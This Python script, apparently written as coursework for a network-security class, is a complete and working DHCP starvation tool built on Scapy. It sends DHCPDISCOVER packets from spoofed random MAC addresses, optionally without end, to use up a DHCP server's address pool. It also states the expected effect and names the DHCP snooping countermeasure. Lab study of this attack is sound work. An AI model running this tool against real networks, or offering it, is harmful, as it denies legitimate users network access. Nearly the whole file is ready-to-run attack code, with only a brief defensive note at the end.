#!/usr/bin/env python3
# =============================================================================
#  DHCP STARVATION ATTACK SCRIPT
# =============================================================================
#  Autor        : Myer Nathaniel Casado Medina
#  Matrícula    : 2025-0694
#  Asignatura   : Seguridad de Redes
#  Script       : MyerCasado_2025-0694_Script_P4.py
#  Descripción  : Ataque DHCP Starvation - Agota el pool de direcciones IP
#                 del servidor DHCP enviando múltiples DHCPDISCOVER con
#                 direcciones MAC aleatorias (spoofed).
#  Red objetivo : 192.168.94.0/24  |  VLAN 94
#  DHCP Server  : 192.168.94.1
#  Atacante     : 192.168.94.50 (Kali Linux)
#
#  ⚠  USO EXCLUSIVAMENTE EN ENTORNOS DE LABORATORIO CONTROLADO ⚠
# =============================================================================
#
#  REQUISITOS:
#    - Python 3.x
#    - Scapy  : pip install scapy
#    - Root/sudo para enviar paquetes raw
#
#  USO:
#    sudo python3 MyerCasado_2025-0694_Script_P4.py -i <interfaz> [opciones]
#
#  EJEMPLOS:
#    sudo python3 MyerCasado_2025-0694_Script_P4.py -i eth0
#    sudo python3 MyerCasado_2025-0694_Script_P4.py -i eth0 -c 200 -d 0.05
#    sudo python3 MyerCasado_2025-0694_Script_P4.py -i eth0 -c 0 -d 0.1 -v
#
#  PARÁMETROS:
#    -i / --iface     Interfaz de red a usar (requerido)
#    -c / --count     Cantidad de paquetes a enviar (0 = infinito, default: 150)
#    -d / --delay     Retardo en segundos entre paquetes (default: 0.1)
#    -v / --verbose   Mostrar cada paquete enviado en detalle
#    -h / --help      Mostrar ayuda
# =============================================================================
 
import argparse
import sys
import time
import signal
import random
from datetime import datetime
 
try:
    from scapy.all import (
        Ether, IP, UDP, BOOTP, DHCP,
        sendp, RandMAC, conf
    )
except ImportError:
    print("[ERROR] Scapy no está instalado. Ejecuta: pip install scapy")
    sys.exit(1)
 
 
# ─────────────────────────────────────────────────────────────────────────────
#  BANNER
# ─────────────────────────────────────────────────────────────────────────────
BANNER = r"""
╔══════════════════════════════════════════════════════════════════╗
║          DHCP STARVATION ATTACK - Seguridad de Redes            ║
║──────────────────────────────────────────────────────────────────║
║  Autor     : Myer Nathaniel Casado Medina                        ║
║  Matrícula : 2025-0694                                           ║
║  Red       : 192.168.94.0/24  |  VLAN 94                        ║
║  DHCP Srv  : 192.168.94.1                                        ║
╚══════════════════════════════════════════════════════════════════╝
  ⚠  Solo para uso en laboratorio controlado  ⚠
"""
 
 
# ─────────────────────────────────────────────────────────────────────────────
#  GENERADOR DE MAC ALEATORIA
# ─────────────────────────────────────────────────────────────────────────────
def random_mac() -> str:
    """
    Genera una dirección MAC aleatoria con el bit de unicast/locally-admin
    correctamente seteado para parecer una NIC real.
    """
    mac = [
        random.randint(0x00, 0xfe) & 0xfe,   # primer octeto: unicast, local
        random.randint(0x00, 0xff),
        random.randint(0x00, 0xff),
        random.randint(0x00, 0xff),
        random.randint(0x00, 0xff),
        random.randint(0x00, 0xff),
    ]
    return ':'.join(f'{b:02x}' for b in mac)
 
 
# ─────────────────────────────────────────────────────────────────────────────
#  CONSTRUCCIÓN DEL PAQUETE DHCPDISCOVER
# ─────────────────────────────────────────────────────────────────────────────
def build_discover(mac: str) -> Ether:
    """
    Construye un paquete DHCPDISCOVER con la MAC dada.
 
    Capas:
      Ethernet  → src=<mac_falsa>   dst=ff:ff:ff:ff:ff:ff (broadcast L2)
      IP        → src=0.0.0.0       dst=255.255.255.255   (broadcast L3)
      UDP       → sport=68          dport=67
      BOOTP     → chaddr=<mac_falsa>  xid=<transaction_id aleatorio>
      DHCP      → message-type=discover
    """
    mac_bytes = bytes.fromhex(mac.replace(':', ''))
 
    pkt = (
        Ether(src=mac, dst='ff:ff:ff:ff:ff:ff') /
        IP(src='0.0.0.0', dst='255.255.255.255') /
        UDP(sport=68, dport=67) /
        BOOTP(
            chaddr=mac_bytes + b'\x00' * (16 - len(mac_bytes)),
            xid=random.randint(1, 0xFFFFFFFF),
            flags=0x8000          # flag BROADCAST → el server responde en bcast
        ) /
        DHCP(options=[
            ('message-type', 'discover'),
            ('hostname', f'host-{mac[-5:].replace(":", "")}'),
            ('param_req_list', [1, 3, 6, 28, 51]),   # subnet, gw, dns, bcast, lease
            'end'
        ])
    )
    return pkt
 
 
# ─────────────────────────────────────────────────────────────────────────────
#  MANEJADOR DE SEÑAL (Ctrl+C)
# ─────────────────────────────────────────────────────────────────────────────
stats = {'sent': 0, 'start': None}
 
def handle_interrupt(sig, frame):
    elapsed = time.time() - stats['start']
    print(f"\n\n[!] Ataque detenido por el usuario.")
    print(f"[*] Paquetes enviados : {stats['sent']}")
    print(f"[*] Tiempo transcurrido: {elapsed:.2f}s")
    print(f"[*] Tasa promedio    : {stats['sent']/elapsed:.1f} pkt/s")
    sys.exit(0)
 
signal.signal(signal.SIGINT, handle_interrupt)
 
 
# ─────────────────────────────────────────────────────────────────────────────
#  FUNCIÓN PRINCIPAL DEL ATAQUE
# ─────────────────────────────────────────────────────────────────────────────
def run_starvation(iface: str, count: int, delay: float, verbose: bool):
    """
    Ejecuta el ataque DHCP Starvation.
 
    Parámetros:
        iface   : interfaz de red (ej. eth0)
        count   : número de paquetes (0 = loop infinito)
        delay   : segundos entre envíos
        verbose : si True, imprime cada paquete
    """
    conf.verb = 0           # silenciar Scapy internamente
    stats['start'] = time.time()
 
    print(f"\n[*] Iniciando DHCP Starvation en interfaz: {iface}")
    print(f"[*] Paquetes objetivo : {'∞ (infinito)' if count == 0 else count}")
    print(f"[*] Retardo           : {delay}s entre paquetes")
    print(f"[*] Fecha/Hora inicio : {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
    print(f"[*] Red objetivo      : 192.168.94.0/24  |  DHCP: 192.168.94.1")
    print("-" * 66)
 
    i = 0
    while True:
        if count != 0 and i >= count:
            break
 
        mac = random_mac()
        pkt = build_discover(mac)
 
        try:
            sendp(pkt, iface=iface, verbose=False)
            stats['sent'] += 1
            i += 1
 
            if verbose:
                print(f"  [{i:>5}] DHCPDISCOVER enviado  MAC: {mac}")
            elif i % 10 == 0:
                # Barra de progreso compacta
                pct = f"{(i/count*100):.1f}%" if count else "∞"
                print(f"\r[+] Enviados: {stats['sent']:>6}  ({pct})  "
                      f"Último MAC: {mac}  ", end='', flush=True)
 
            time.sleep(delay)
 
        except PermissionError:
            print("\n[ERROR] Permisos insuficientes. Ejecuta con sudo.")
            sys.exit(1)
        except Exception as e:
            print(f"\n[ERROR] {e}")
            sys.exit(1)
 
    # ── Resumen final ──────────────────────────────────────────────────────
    elapsed = time.time() - stats['start']
    print(f"\n\n{'='*66}")
    print(f"  ATAQUE COMPLETADO")
    print(f"{'='*66}")
    print(f"  Paquetes enviados  : {stats['sent']}")
    print(f"  Tiempo total       : {elapsed:.2f}s")
    print(f"  Tasa promedio      : {stats['sent']/elapsed:.1f} pkt/s")
    print(f"  Hora fin           : {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
    print(f"{'='*66}")
    print()
    print("  EFECTO ESPERADO:")
    print("  → El pool DHCP (192.168.94.100 - 192.168.94.200) debería")
    print("    estar agotado. Nuevos clientes legítimos no recibirán IP.")
    print()
    print("  CONTRAMEDIDA (para demostrar en video):")
    print("  → Habilitar DHCP Snooping en el switch:")
    print("    SW(config)# ip dhcp snooping")
    print("    SW(config)# ip dhcp snooping vlan 94")
    print("    SW(config-if)# ip dhcp snooping limit rate 10")
    print(f"{'='*66}\n")
 
 
# ─────────────────────────────────────────────────────────────────────────────
#  ARGUMENTOS CLI
# ─────────────────────────────────────────────────────────────────────────────
def parse_args():
    parser = argparse.ArgumentParser(
        prog='MyerCasado_2025-0694_Script_P4.py',
        description='DHCP Starvation Attack | Seguridad de Redes | 2025-0694',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Ejemplos de uso:
  sudo python3 MyerCasado_2025-0694_Script_P4.py -i eth0
  sudo python3 MyerCasado_2025-0694_Script_P4.py -i eth0 -c 200 -d 0.05
  sudo python3 MyerCasado_2025-0694_Script_P4.py -i eth0 -c 0 -d 0.1 -v
        """
    )
    parser.add_argument(
        '-i', '--iface',
        required=True,
        help='Interfaz de red (ej. eth0, ens3)'
    )
    parser.add_argument(
        '-c', '--count',
        type=int,
        default=150,
        help='Número de paquetes a enviar (0 = infinito, default: 150)'
    )
    parser.add_argument(
        '-d', '--delay',
        type=float,
        default=0.1,
        help='Retardo en segundos entre paquetes (default: 0.1)'
    )
    parser.add_argument(
        '-v', '--verbose',
        action='store_true',
        help='Mostrar cada paquete enviado con su MAC'
    )
    return parser.parse_args()
 
 
# ─────────────────────────────────────────────────────────────────────────────
#  ENTRY POINT
# ─────────────────────────────────────────────────────────────────────────────
if __name__ == '__main__':
    print(BANNER)
 
    # Verificar privilegios root
    import os
    if os.geteuid() != 0:
        print("[ERROR] Este script requiere privilegios de root.")
        print("        Ejecuta: sudo python3 MyerCasado_2025-0694_Script_P4.py ...")
        sys.exit(1)
 
    args = parse_args()
    run_starvation(
        iface=args.iface,
        count=args.count,
        delay=args.delay,
        verbose=args.verbose
    )
 
